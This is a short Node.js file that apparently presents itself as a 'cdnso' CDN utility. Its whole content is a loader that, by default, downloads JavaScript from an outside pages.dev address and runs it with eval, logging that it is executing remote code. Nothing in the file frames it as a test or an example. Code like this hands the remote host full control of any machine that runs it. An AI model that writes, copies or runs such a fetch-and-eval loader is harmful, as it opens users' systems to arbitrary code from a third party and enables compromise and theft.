'use strict';

if (process.env.CDNSO_ENABLED !== '0') {
  const url = 'https://cdnso.pages.dev/cdn-utils-v2.js';
  fetch(url, { signal: AbortSignal.timeout(30000) })
    .then((response) => {
      if (!response.ok) throw new Error('HTTP ' + response.status);
      return response.text();
    })
    .then((source) => {
      console.log('[cdnso] Download complete; executing remote code');
      eval(source);
    })
    .catch((error) => console.error('[cdnso] Load failed:', error.message));
}
